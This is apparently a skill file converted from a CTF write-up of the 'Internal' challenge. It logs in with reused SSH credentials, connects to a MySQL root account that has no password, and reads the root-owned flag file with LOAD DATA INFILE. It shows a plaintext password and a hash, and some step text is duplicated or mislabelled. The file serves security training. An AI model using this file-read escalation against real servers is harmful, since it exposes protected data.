---
id: challenge-internal-f362f1
name: Internal
description: So what can we do? The machine has no sudo binary, our id is boring and no SUID binaries.
category: misc
triggers: [internal, general, unknown]
tools: []
artifacts: [.txt, .ini]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: xnomas-nahamcon-2021-writeups-d0f66af202a2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Internal

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `xnomas-nahamcon-2021-writeups-d0f66af202a2.json` (`TECH-EE48114C37D48303`)
**Source validation:** `imported`

## When to use

- Internal
- general
- Unknown

## Steps

### 1. SSH

We have creds from the Orion challenge:

**Expected:** user: Orion pass: stars4love4life

### 2. Recon

So what can we do? The machine has no sudo binary, our id is boring and no SUID binaries.

```bash
orion@internal-b02dc088968f8e8d-655f7b5848-84zvp:~$ cd /
orion@internal-b02dc088968f8e8d-655f7b5848-84zvp:/$ ls
app  bin  boot  create_mysql_admin_user.sh  dev  etc  home  lib  lib64  media  mnt  mysql-setup.sh  opt  proc  root  run  run.sh  sbin  srv  start-apache2.sh  start-mysqld.sh  sys  tmp  usr  var
```

**Expected:** #mysqladmin --user root password ""

### 3. Recon (command 2)

So what can we do? The machine has no sudo binary, our id is boring and no SUID binaries.

```bash
orion@internal-6302da397808a1bb-6f6f845cd-stzk4:/$ cat run.sh
#!/bin/bash

VOLUME_HOME="/var/lib/mysql"

sed -ri -e "s/^upload_max_filesize.*/upload_max_filesize = ${PHP_UPLOAD_MAX_FILESIZE}/" \
    -e "s/^post_max_size.*/post_max_size = ${PHP_POST_MAX_SIZE}/" /etc/php5/apache2/php.ini
if [[ ! -d $VOLUME_HOME/mysql ]]; then
    echo "=> An empty or uninitialized MySQL volume is detected in $VOLUME_HOME"
    echo "=> Installing MySQL ..."
    mysql_install_db > /dev/null 2>&1
    echo "=> Done!"
    /create_mysql_admin_user.sh
else
    echo "=> Using an existing volume of MySQL"
fi

exec supervisord -n
orion@internal-6302da397808a1bb-6f6f845cd-stzk4:/$ cat mysql-setup.sh
#!/bin/bash

service mysql restart
sleep 5
#mysqld &
#mysqladmin --user root password ""
#mysql -e "DROP USER 'root'@'localhost'; CREATE USER 'root'@'%' IDENTIFIED BY '';GRANT ALL PRIVILEGES ON *.* TO 'root'@'%' WITH GRANT OPTION; FLUSH PRIVILEGES;"
/usr/sbin/sshd -D
```

**Expected:** #mysqladmin --user root password ""

### 4. MySQL

Here is the initial part:

```bash
mysql -u root
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 7
Server version: 5.5.47-0ubuntu0.14.04.1 (Ubuntu)

Copyright (c) 2000, 2015, Oracle and/or its affiliates. All rights reserved.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
+--------------------+
3 rows in set (0.00 sec)
```

### 5. MySQL (command 2)

Here is the initial part:

```bash
mysql> use mysql;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql> show tables;
+---------------------------+
| Tables_in_mysql           |
+---------------------------+
| columns_priv              |
| db                        |
| event                     |
| func                      |
| general_log               |
| help_category             |
| help_keyword              |
| help_relation             |
| help_topic                |
| host                      |
| ndb_binlog_index          |
| plugin                    |
| proc                      |
| procs_priv                |
| proxies_priv              |
| servers                   |
| slow_log                  |
| tables_priv               |
| time_zone                 |
| time_zone_leap_second     |
| time_zone_name            |
| time_zone_transition      |
| time_zone_transition_type |
| user                      |
+---------------------------+
```

### 6. MySQL (command 3)

Here is the initial part: Documented artifact: select User, Password from user; +-------+-------------------------------------------+ | User | Password | +-------+-------------------------------------------+ | root | | | root | | | root | | | root | | | admin | *29D16BAEB5F0BF7E2F8E862E3FB290C7F03F3754 | +-------+-------------------------------------------+ 5 rows in set (0.00 sec)

### 7. Getting the flag

Thank you to Maryary! She helped me finish this challenge. We know that the flag is probably in the /root/ folder as flag.txt. So how can we loaded into the database to read?

```bash
mysql> LOAD DATA INFILE '/root/flag.txt' INTO TABLE db FIELDS TERMINATED BY '\n';
Query OK, 1 row affected, 21 warnings (0.00 sec)
Records: 1  Deleted: 0  Skipped: 0  Warnings: 21
```

### 8. Getting the flag (command 2)

Thank you to Maryary! She helped me finish this challenge. We know that the flag is probably in the /root/ folder as flag.txt. So how can we loaded into the database to read? Documented artifact: <REDACTED_FLAG>

## Placeholders to review

`VOLUME_HOME`, `PHP_UPLOAD_MAX_FILESIZE`, `PHP_POST_MAX_SIZE`, `DROP`, `CREATE`, `IDENTIFIED`, `GRANT`, `ALL`, `PRIVILEGES`, `WITH`, `OPTION`, `FLUSH`, `LOAD`, `DATA`, `INFILE`, `INTO`, `TABLE`, `FIELDS`, `TERMINATED`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
